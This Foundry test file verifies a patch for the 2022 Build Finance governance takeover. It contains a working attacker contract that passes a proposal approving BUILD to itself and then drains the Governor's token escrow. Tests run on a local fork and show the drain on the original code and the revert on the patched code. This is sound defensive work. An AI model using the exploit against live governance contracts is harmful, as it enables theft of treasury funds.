// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Build Finance governance takeover (Feb 2022).
//
// The fix (patch/fix.diff): Governance.execute() rejects a proposal that calls approve,
// increaseAllowance, transfer or transferFrom on votingToken (BUILD), the token the
// Governor holds in escrow for its voters. Other calls to BUILD (mint, setGovernance)
// still execute. The
// patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-02-BuildF_exp --match-path test/BuildF_patch.sol -vv

interface IBuildToken {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function decimals() external view returns (uint8);
    function governance() external view returns (address);
    function mint(address, uint256) external;
}

interface IBuildGovernance {
    function propose(address target, uint256 value, bytes memory data) external returns (uint256);
    function vote(uint256 proposalId, bool support) external;
    function execute(uint256 proposalId, address target, uint256 value, bytes memory data)
        external
        payable
        returns (bytes memory);
    function state(uint256 proposalId) external view returns (uint8);
    function proposalCount() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function withdraw() external;
}

address constant BUILD_ADDR = 0x6e36556B3ee5Aa28Def2a8EC3DAe30eC2B208739;
address constant GOVERNANCE_ADDR = 0x5A6eBeB61A80B2a2a5e0B4D893D731358d888583;
IBuildToken constant BUILD = IBuildToken(BUILD_ADDR);
IBuildGovernance constant GOVERNANCE = IBuildGovernance(GOVERNANCE_ADDR);

/// The DeFiHackLabs attack from test/BuildF_exp.sol, moved into its own contract so it
/// can run against both versions. The proposal body is BUILD.approve(this, max).
contract BuildFAttacker {
    function _approveData() internal view returns (bytes memory) {
        return abi.encodeWithSelector(IBuildToken.approve.selector, address(this), type(uint256).max);
    }

    function prepare() external {
        BUILD.approve(GOVERNANCE_ADDR, type(uint256).max);
        GOVERNANCE.propose(BUILD_ADDR, 0, _approveData());
    }

    function run(uint256 proposalId) external {
        GOVERNANCE.execute(proposalId, BUILD_ADDR, 0, _approveData());
        BUILD.transferFrom(GOVERNANCE_ADDR, address(this), BUILD.balanceOf(GOVERNANCE_ADDR));
    }
}

/// An honest proposal target: a parameter only the Governor may set.
contract GovernedBox {
    uint256 public value;

    function store(uint256 v) external {
        require(msg.sender == GOVERNANCE_ADDR, "only governance");
        value = v;
    }
}

contract BuildFPatchTest is Test {
    address constant SEED_HOLDER = 0x562680a4dC50ed2f14d75BF31f494cfE0b8D10a1;
    address constant VOTER = 0xf41c13f4E2f750408fC6eb5cF0E34225D52E7002;
    uint256 constant SEED = 101_529_401_443_281_484_977; // ~101.53 BUILD, just over proposalThreshold
    string constant PATCHED_RUNTIME = "patch/runtime/0x5a6ebeb61a80b2a2a5e0b4d893d731358d888583.hex";
    string constant REVERT_REASON = "Governance::execute: cannot spend the escrowed voting token";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_235_712);
        vm.label(GOVERNANCE_ADDR, "Governance");
        vm.label(BUILD_ADDR, "BUILD");
    }

    function _applyPatch() internal {
        vm.etch(GOVERNANCE_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same steps as the PoC: seed, propose, whale votes FOR, wait out the execution period.
    function _passMaliciousProposal() internal returns (BuildFAttacker attacker, uint256 id) {
        attacker = new BuildFAttacker();
        vm.prank(SEED_HOLDER);
        BUILD.transfer(address(attacker), SEED);
        attacker.prepare();
        id = GOVERNANCE.proposalCount();
        assertEq(id, 8, "proposal id");

        vm.prank(VOTER);
        BUILD.approve(GOVERNANCE_ADDR, type(uint256).max);
        vm.prank(VOTER);
        GOVERNANCE.vote(id, true);

        vm.warp(1_655_436_437);
        assertEq(GOVERNANCE.state(id), 3, "ReadyForExecution");
    }

    /// Control: on the original code the passed proposal drains the Governor's escrow.
    function test_vulnerable_treasuryDrained() public {
        (BuildFAttacker attacker, uint256 id) = _passMaliciousProposal();
        uint256 govBefore = BUILD.balanceOf(GOVERNANCE_ADDR);
        attacker.run(id);
        emit log_named_decimal_uint("vulnerable: Governance BUILD before", govBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker BUILD after", BUILD.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: Governance BUILD after", BUILD.balanceOf(GOVERNANCE_ADDR), 18);
        assertEq(BUILD.balanceOf(GOVERNANCE_ADDR), 0, "escrow drained");
        assertEq(BUILD.balanceOf(address(attacker)), govBefore, "attacker took everything");
    }

    /// The same passed proposal cannot be executed on the patched Governor; the escrow is untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (BuildFAttacker attacker, uint256 id) = _passMaliciousProposal();
        uint256 govBefore = BUILD.balanceOf(GOVERNANCE_ADDR);

        vm.expectRevert(bytes(REVERT_REASON));
        attacker.run(id);

        emit log_named_decimal_uint("patched: Governance BUILD before", govBefore, 18);
        emit log_named_decimal_uint("patched: Governance BUILD after", BUILD.balanceOf(GOVERNANCE_ADDR), 18);
        emit log_named_decimal_uint("patched: attacker BUILD after", BUILD.balanceOf(address(attacker)), 18);
        assertEq(BUILD.balanceOf(GOVERNANCE_ADDR), govBefore, "escrow intact");
        assertEq(BUILD.balanceOf(address(attacker)), 0, "attacker got nothing");
        assertEq(BUILD.allowance(GOVERNANCE_ADDR, address(attacker)), 0, "no allowance granted");
        assertEq(GOVERNANCE.state(id), 3, "proposal not marked executed");

        // The whale's locked votes are still fully withdrawable once its lock expires.
        uint256 locked = GOVERNANCE.balanceOf(VOTER);
        uint256 voterBefore = BUILD.balanceOf(VOTER);
        vm.prank(VOTER);
        GOVERNANCE.withdraw();
        assertEq(BUILD.balanceOf(VOTER), voterBefore + locked, "voter withdraws its escrow");
        emit log_named_decimal_uint("patched: voter withdrew", locked, 18);
    }

    /// Passes `data` (proposed by a fresh 101.53 BUILD holder, whale votes FOR) and executes it.
    function _passAndExecute(address target, bytes memory data) internal returns (uint256 id) {
        address proposer = makeAddr("proposer");
        vm.prank(SEED_HOLDER);
        BUILD.transfer(proposer, SEED);
        vm.startPrank(proposer);
        BUILD.approve(GOVERNANCE_ADDR, type(uint256).max);
        GOVERNANCE.propose(target, 0, data);
        vm.stopPrank();
        id = GOVERNANCE.proposalCount();

        vm.prank(VOTER);
        BUILD.approve(GOVERNANCE_ADDR, type(uint256).max);
        vm.prank(VOTER);
        GOVERNANCE.vote(id, true);

        vm.warp(block.timestamp + 172_001);
        assertEq(GOVERNANCE.state(id), 3, "ReadyForExecution");
        GOVERNANCE.execute(id, target, 0, data);
        assertEq(GOVERNANCE.state(id), 4, "Executed");
    }

    /// The Governor's main power over its token still works on the patched code: a passed
    /// BUILD.mint proposal executes. Until the takeover (proposal 7, setGovernance, tx
    /// 0x544e5849b71b98393f41d641683586d0b519c46a2eeac9bcb351917f40258a85, block 14,182,038)
    /// BUILD's governance was this Governor. At the PoC's fork block it is the attacker, and the
    /// sparse anvil dump holds 0 in that slot, so restore the pre-takeover value: BUILD slot 5 packs
    /// ERC20Detailed._decimals (offset 0) and BUILD.governance (offset 1); the word below is
    /// `cast storage 0x6e36556B3ee5Aa28Def2a8EC3DAe30eC2B208739 5 --block 14182037` on mainnet.
    function test_patched_mintProposalExecutes() public {
        _applyPatch();
        vm.store(BUILD_ADDR, bytes32(uint256(5)),
            bytes32(0x00000000000000000000005a6ebeb61a80b2a2a5e0b4d893d731358d88858312));
        assertEq(BUILD.governance(), GOVERNANCE_ADDR, "Governor is BUILD's governance");
        assertEq(BUILD.decimals(), 18, "decimals preserved");

        address grantee = makeAddr("grantee");
        uint256 supplyBefore = BUILD.totalSupply();
        uint256 govBefore = BUILD.balanceOf(GOVERNANCE_ADDR);
        _passAndExecute(BUILD_ADDR, abi.encodeWithSelector(IBuildToken.mint.selector, grantee, 1_000e18));

        assertEq(BUILD.balanceOf(grantee), 1_000e18, "mint proposal executed");
        assertEq(BUILD.totalSupply(), supplyBefore + 1_000e18, "supply grew by the minted amount");
        // Proposer + voter escrow arrived, nothing left the Governor.
        assertGe(BUILD.balanceOf(GOVERNANCE_ADDR), govBefore, "escrow not spent");
        emit log_named_decimal_uint("patched: minted to grantee by proposal", BUILD.balanceOf(grantee), 18);
    }

    /// The patched Governor still executes honest proposals to other targets and returns escrow.
    function test_patched_honestProposalExecutes() public {
        _applyPatch();
        GovernedBox box = new GovernedBox();
        bytes memory data = abi.encodeWithSelector(GovernedBox.store.selector, 42);

        address proposer = makeAddr("proposer");
        vm.prank(SEED_HOLDER);
        BUILD.transfer(proposer, SEED);
        vm.startPrank(proposer);
        BUILD.approve(GOVERNANCE_ADDR, type(uint256).max);
        GOVERNANCE.propose(address(box), 0, data);
        vm.stopPrank();
        uint256 id = GOVERNANCE.proposalCount();

        vm.prank(VOTER);
        BUILD.approve(GOVERNANCE_ADDR, type(uint256).max);
        vm.prank(VOTER);
        GOVERNANCE.vote(id, true);

        vm.warp(block.timestamp + 172_001);
        assertEq(GOVERNANCE.state(id), 3, "ReadyForExecution");
        GOVERNANCE.execute(id, address(box), 0, data);
        assertEq(box.value(), 42, "honest proposal executed");
        assertEq(GOVERNANCE.state(id), 4, "Executed");

        // The proposer gets its locked BUILD back.
        vm.prank(proposer);
        GOVERNANCE.withdraw();
        assertEq(BUILD.balanceOf(proposer), SEED, "proposer withdraws its escrow");
    }
}
